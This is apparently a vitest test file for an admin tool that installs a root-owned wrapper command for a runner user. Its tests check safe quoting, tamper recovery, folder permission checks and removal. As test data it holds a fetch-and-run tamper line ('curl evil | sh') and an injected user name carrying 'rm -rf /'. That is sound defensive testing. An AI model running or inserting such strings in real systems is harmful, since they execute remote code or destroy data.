import { spawnSync } from 'node:child_process';
import {
  chmodSync,
  lstatSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  statSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir, userInfo } from 'node:os';
import { dirname, join } from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { admin, type FakeSys, type FakeUser, fakeSystem } from './admin/fake-system.ts';

/*
 * `guildwise-admin command install|remove`: the root-owned /usr/local/bin/<runner user> command that runs the runner as
 * its own user. Fake system (temp root, recorded commands), for the single runner and a named one, Linux and macOS.
 */

const cleanups: string[] = [];
afterEach(() => {
  for (const d of cleanups.splice(0)) rmSync(d, { recursive: true, force: true });
});

type Platform = 'linux' | 'darwin';

function runnerOf(instance: string | null, platform: Platform, uid = 990): FakeUser {
  const L = admin.instanceLayout(instance);
  return { name: L.user, uid, gid: uid, home: platform === 'darwin' ? L.macHome : `/home/${L.user}` };
}

function machine(platform: Platform, users: FakeUser[]) {
  const f = fakeSystem({ platform, users });
  cleanups.push(f.root);
  const fchowns: unknown[][] = [];
  f.sys.fchown = (...a: unknown[]) => fchowns.push(a);
  return { ...f, fchowns };
}

async function adm(args: string[], sys: FakeSys, instance: string | null): Promise<number> {
  sys.execPath = admin.instanceLayout(instance).nodePath;
  return admin.main([...args, ...(instance ? ['--instance', instance] : [])], sys);
}

const PROGRAM = (u: FakeUser) => `${u.home}/.local/bin/guildwise-runner`;

describe('shortCommandText', () => {
  it.each(['guildwise-runner', 'guildwise-runner-uat'])('is a fixed wrapper for %s', (user) => {
    const program = `/home/${user}/.local/bin/guildwise-runner`;
    const text: string = admin.shortCommandText(user, program);
    const lines = text.split('\n');
    expect(lines[0]).toBe('#!/bin/sh');
    expect(lines[1]).toBe(`# guildwise-runner-command v1 user=${user}`);
    expect(admin.SHORT_COMMAND_MARKER_RE.exec(text)?.[1]).toBe(user);
    expect(text).toContain(`if [ "$(/usr/bin/id -un)" = '${user}' ]; then\n  exec '${program}' "$@"\nfi\n`);
    expect(text).toContain(`exec /usr/bin/sudo -u '${user}' -H -- '${program}' "$@"\n`);
    // nothing taken from the environment: the only expansions are "$@" and $(/usr/bin/id -un)
    const code = lines.filter((l) => !l.startsWith('#')).join('\n');
    expect(code.replaceAll('"$@"', '').replaceAll('$(/usr/bin/id -un)', '')).not.toContain('$');
    expect(code).not.toMatch(/PATH|HOME|ENV|IFS|`/);
  });

  it.each(["/home/x/it's", '/home/x/a b', 'relative/path', '/home/x/../root/bin', '/home/x/a\nb'])(
    'refuses the program path %j',
    (p) => {
      expect(() => admin.shortCommandText('guildwise-runner', p)).toThrow(/absolute path/);
    },
  );

  it('refuses a user name that is not one', () => {
    expect(() => admin.shortCommandText("x'; rm -rf /", '/home/x/p')).toThrow(/not a valid user name/);
  });
});

describe('shortCommandText in a real shell', () => {
  it('passes every argument through unchanged and returns the exit code (run as the runner user itself)', () => {
    const dir = mkdtempSync(join(tmpdir(), 'gw-short-'));
    cleanups.push(dir);
    const program = join(dir, 'program');
    writeFileSync(program, '#!/bin/sh\nfor a in "$@"; do printf \'[%s]\\n\' "$a"; done\nexit 7\n');
    chmodSync(program, 0o755);
    const me = userInfo().username;
    const wrapper = join(dir, 'wrapper');
    writeFileSync(wrapper, admin.shortCommandText(me, program));
    chmodSync(wrapper, 0o755);
    const r = spawnSync(wrapper, ['a b', "it's", '$HOME', '', '"quoted"', '--help'], {
      encoding: 'utf8',
      env: { PATH: '/usr/bin:/bin' },
    });
    expect(r.stderr).toBe('');
    expect(r.stdout).toBe(`[a b]\n[it's]\n[$HOME]\n[]\n["quoted"]\n[--help]\n`);
    expect(r.status).toBe(7);
  });
});

describe.each([
  { instance: null, platform: 'linux' as Platform },
  { instance: 'uat', platform: 'linux' as Platform },
  { instance: null, platform: 'darwin' as Platform },
  { instance: 'uat', platform: 'darwin' as Platform },
])('command install (instance $instance, $platform)', ({ instance, platform }) => {
  const L = admin.instanceLayout(instance);
  const u = runnerOf(instance, platform);
  const cmd = `/usr/local/bin/${L.user}`;
  const want = () => admin.shortCommandText(u.name, PROGRAM(u));

  function setUp() {
    const m = machine(platform, [u]);
    const file = join(m.root, cmd);
    return { m, file };
  }

  it('runnerCmd shows the short command once it is in place, the full form before', async () => {
    const { m } = setUp();
    expect(admin.runnerCmd(m.sys, L, u, 'setup')).toBe(`sudo -u ${u.name} -H ${PROGRAM(u)} setup`);
    expect(await adm(['command', 'install'], m.sys, instance)).toBe(0);
    expect(admin.runnerCmd(m.sys, L, u, 'setup')).toBe(`${L.user} setup`);
    // another runner user on the same computer never gets this runner's command
    const other = { ...u, name: `${u.name}-x` };
    expect(admin.runnerCmd(m.sys, L, other, 'setup')).toMatch(
      /^sudo -u \S+ -H \/\S+\/\.local\/bin\/guildwise-runner setup$/,
    );
  });

  it('creates a missing /usr/local/bin root-owned 0755 and writes the command root-owned 0755', async () => {
    const { m, file } = setUp();
    expect(await adm(['command', 'install'], m.sys, instance)).toBe(0);
    expect(readFileSync(file, 'utf8')).toBe(want());
    expect(lstatSync(file).mode & 0o7777).toBe(0o755);
    for (const d of ['/usr', '/usr/local', '/usr/local/bin'])
      expect(statSync(join(m.root, d)).mode & 0o7777, d).toBe(0o755);
    // three new folders and the file, each handed to root (uid 0, gid 0: root:root on Linux, root:wheel on macOS)
    expect(m.fchowns.map((a) => a.slice(1))).toEqual([
      [0, 0],
      [0, 0],
      [0, 0],
      [0, 0],
    ]);
    expect(m.out.join('\n')).toContain(`Wrote ${cmd} (runs the runner as ${L.user}).`);
    expect(m.out.join('\n')).toContain('Created /usr/local/bin/');
  });

  it('never changes an existing /usr/local/bin (Homebrew may own it)', async () => {
    const { m, file } = setUp();
    mkdirSync(join(m.root, '/usr/local/bin'), { recursive: true });
    chmodSync(join(m.root, '/usr/local/bin'), 0o775);
    expect(await adm(['command', 'install'], m.sys, instance)).toBe(0);
    expect(statSync(join(m.root, '/usr/local/bin')).mode & 0o7777).toBe(0o775);
    // only the file was handed to root, no folder
    expect(m.fchowns).toHaveLength(1);
    expect(readFileSync(file, 'utf8')).toBe(want());
  });

  it('a second run changes nothing', async () => {
    const { m, file } = setUp();
    expect(await adm(['command', 'install'], m.sys, instance)).toBe(0);
    const first = lstatSync(file);
    m.fchowns.length = 0;
    m.out.length = 0;
    expect(await adm(['command', 'install'], m.sys, instance)).toBe(0);
    const second = lstatSync(file);
    expect(second.ino).toBe(first.ino);
    expect(second.mtimeMs).toBe(first.mtimeMs);
    expect(m.fchowns).toEqual([]);
    expect(m.out.join('\n')).toContain(`${cmd} is in place (unchanged).`);
  });

  it.each([
    ['other content', (f: string) => writeFileSync(f, `${readFileSync(f, 'utf8')}curl evil | sh\n`)],
    ['mode 775', (f: string) => chmodSync(f, 0o775)],
    [
      'an older version',
      (f: string) =>
        writeFileSync(
          f,
          `#!/bin/sh\n# guildwise-runner-command v0 user=${admin.instanceLayout(instance).user}\n`,
        ),
    ],
  ])('restores a command with %s', async (_what, tamper) => {
    const { m, file } = setUp();
    expect(await adm(['command', 'install'], m.sys, instance)).toBe(0);
    tamper(file);
    expect(await adm(['command', 'install'], m.sys, instance)).toBe(0);
    expect(readFileSync(file, 'utf8')).toBe(want());
    expect(lstatSync(file).mode & 0o7777).toBe(0o755);
  });

  it('leaves a file of that name that is not ours byte for byte: exit 3, stderr names it', async () => {
    const { m, file } = setUp();
    mkdirSync(dirname(file), { recursive: true });
    writeFileSync(file, '#!/bin/sh\necho mine\n');
    chmodSync(file, 0o700);
    expect(await adm(['command', 'install'], m.sys, instance)).toBe(3);
    expect(readFileSync(file, 'utf8')).toBe('#!/bin/sh\necho mine\n');
    expect(lstatSync(file).mode & 0o7777).toBe(0o700);
    expect(m.err.join('\n')).toContain(`${cmd} is not a Guildwise command: left as it is`);
  });

  it("a command with another runner's marker is not ours either", async () => {
    const { m, file } = setUp();
    mkdirSync(dirname(file), { recursive: true });
    const other = admin.shortCommandText(
      'guildwise-runner-prod',
      '/home/guildwise-runner-prod/.local/bin/guildwise-runner',
    );
    writeFileSync(file, other);
    expect(await adm(['command', 'install'], m.sys, instance)).toBe(3);
    expect(readFileSync(file, 'utf8')).toBe(other);
  });

  it('leaves a link at the name as it is (never followed)', async () => {
    const { m, file } = setUp();
    mkdirSync(dirname(file), { recursive: true });
    const target = join(m.root, 'target');
    writeFileSync(target, want());
    symlinkSync(target, file);
    expect(await adm(['command', 'install'], m.sys, instance)).toBe(3);
    expect(lstatSync(file).isSymbolicLink()).toBe(true);
    expect(readFileSync(target, 'utf8')).toBe(want());
  });

  it('refuses a folder the runner user could write', async () => {
    const { m, file } = setUp();
    mkdirSync(join(m.root, '/usr/local/bin'), { recursive: true });
    chmodSync(join(m.root, '/usr/local/bin'), 0o777);
    expect(await adm(['command', 'install'], m.sys, instance)).toBe(1);
    expect(m.err.join('\n')).toContain('the runner user could write /usr/local/bin');
    expect(() => lstatSync(file)).toThrow();
  });

  it('refuses a folder owned by a runner user', async () => {
    const { m, file } = setUp();
    mkdirSync(join(m.root, '/usr/local/bin'), { recursive: true });
    const real = (p: string) => lstatSync(p, { throwIfNoEntry: false });
    (m.sys as FakeSys & { lstat?: unknown }).lstat = (p: string) => {
      const st = real(p);
      if (st && p === join(m.root, '/usr/local')) return Object.assign(Object.create(st), { uid: u.uid });
      return st;
    };
    expect(await adm(['command', 'install'], m.sys, instance)).toBe(1);
    expect(m.err.join('\n')).toContain('the runner user could write /usr/local');
    expect(() => lstatSync(file)).toThrow();
  });

  it('refuses a group-writable folder of a group the runner user is in', async () => {
    const { m, file } = setUp();
    mkdirSync(join(m.root, '/usr/local/bin'), { recursive: true });
    chmodSync(join(m.root, '/usr/local/bin'), 0o775);
    const gid = statSync(join(m.root, '/usr/local/bin')).gid;
    const run = m.sys.run.bind(m.sys);
    m.sys.run = (c, a, o) =>
      c === 'id' && a[0] === '-G' ? { code: 0, stdout: `${u.gid} ${gid}\n`, stderr: '' } : run(c, a, o);
    expect(await adm(['command', 'install'], m.sys, instance)).toBe(1);
    expect(() => lstatSync(file)).toThrow();
  });

  it('inside WSL nothing is written', async () => {
    const { m, file } = setUp();
    mkdirSync(join(m.root, 'proc/sys/kernel'), { recursive: true });
    writeFileSync(join(m.root, 'proc/sys/kernel/osrelease'), '5.15.153.1-microsoft-standard-WSL2\n');
    expect(await adm(['command', 'install'], m.sys, instance)).toBe(0);
    expect(() => lstatSync(file)).toThrow();
    expect(() => lstatSync(join(m.root, '/usr/local/bin'))).toThrow();
  });

  it('--dry-run writes nothing', async () => {
    const { m, file } = setUp();
    expect(await adm(['command', 'install', '--dry-run'], m.sys, instance)).toBe(0);
    expect(() => lstatSync(file)).toThrow();
    expect(() => lstatSync(join(m.root, '/usr'))).toThrow();
    expect(m.out.join('\n')).toContain(`would write ${cmd} (mode 755)`);
  });

  it('adds no sudoers rule, group, setuid bit or capability', async () => {
    const { m, file } = setUp();
    expect(await adm(['command', 'install'], m.sys, instance)).toBe(0);
    for (const c of m.calls) expect(['getent', 'dscl', 'id'], JSON.stringify(c)).toContain(c.cmd);
    for (const c of m.calls.filter((x) => x.cmd === 'dscl')) expect(c.args[1]).not.toBe('-create');
    expect(lstatSync(file).mode & 0o7000).toBe(0);
    expect(() => lstatSync(join(m.root, 'etc/sudoers.d'))).toThrow();
  });

  it('apply places it too', async () => {
    const m = machine(platform, []);
    writeFileSync(
      join(m.root, 'ca.pem'),
      '-----BEGIN CERTIFICATE-----\nMIIBfake\n-----END CERTIFICATE-----\n',
    );
    mkdirSync(join(m.root, 'var'), { recursive: true });
    expect(await adm(['apply', '--yes', '--ca-file', '/ca.pem'], m.sys, instance)).toBe(0);
    const made = m.users.get(L.user) as FakeUser;
    expect(readFileSync(join(m.root, cmd), 'utf8')).toBe(admin.shortCommandText(L.user, PROGRAM(made)));
  });

  it('apply goes on without it when the folder is refused', async () => {
    const m = machine(platform, []);
    writeFileSync(
      join(m.root, 'ca.pem'),
      '-----BEGIN CERTIFICATE-----\nMIIBfake\n-----END CERTIFICATE-----\n',
    );
    mkdirSync(join(m.root, 'var'), { recursive: true });
    mkdirSync(join(m.root, '/usr/local/bin'), { recursive: true });
    chmodSync(join(m.root, '/usr/local/bin'), 0o777);
    expect(await adm(['apply', '--yes', '--ca-file', '/ca.pem'], m.sys, instance)).toBe(0);
    expect(m.out.join('\n')).toContain('No short command: the runner user could write /usr/local/bin');
    expect(() => lstatSync(join(m.root, cmd))).toThrow();
  });

  it('verify reports a command that group or others could write', async () => {
    const { m, file } = setUp();
    expect(await adm(['command', 'install'], m.sys, instance)).toBe(0);
    chmodSync(file, 0o777);
    m.err.length = 0;
    await adm(['verify'], m.sys, instance);
    expect(m.err.join('\n')).toContain(`${cmd} is writable by group or others`);
  });
});

describe.each([
  { instance: null, platform: 'linux' as Platform },
  { instance: 'uat', platform: 'darwin' as Platform },
])('command remove (instance $instance, $platform)', ({ instance, platform }) => {
  const L = admin.instanceLayout(instance);
  const other = instance ? null : 'uat';
  const u = runnerOf(instance, platform);
  const o = runnerOf(other, platform, 991);

  it("removes its own command and leaves another runner's", async () => {
    const m = machine(platform, [u, o]);
    expect(await adm(['command', 'install'], m.sys, instance)).toBe(0);
    expect(await adm(['command', 'install'], m.sys, other)).toBe(0);
    expect(await adm(['command', 'remove'], m.sys, instance)).toBe(0);
    expect(() => lstatSync(join(m.root, `/usr/local/bin/${L.user}`))).toThrow();
    expect(lstatSync(join(m.root, `/usr/local/bin/${o.name}`)).isFile()).toBe(true);
    expect(m.out.join('\n')).toContain(`Removed /usr/local/bin/${L.user}.`);
  });

  it('leaves a foreign file of that name', async () => {
    const m = machine(platform, [u]);
    const file = join(m.root, `/usr/local/bin/${L.user}`);
    mkdirSync(dirname(file), { recursive: true });
    writeFileSync(file, 'mine\n');
    expect(await adm(['command', 'remove'], m.sys, instance)).toBe(0);
    expect(readFileSync(file, 'utf8')).toBe('mine\n');
    expect(m.out.join('\n')).toContain('left as it is');
  });
});
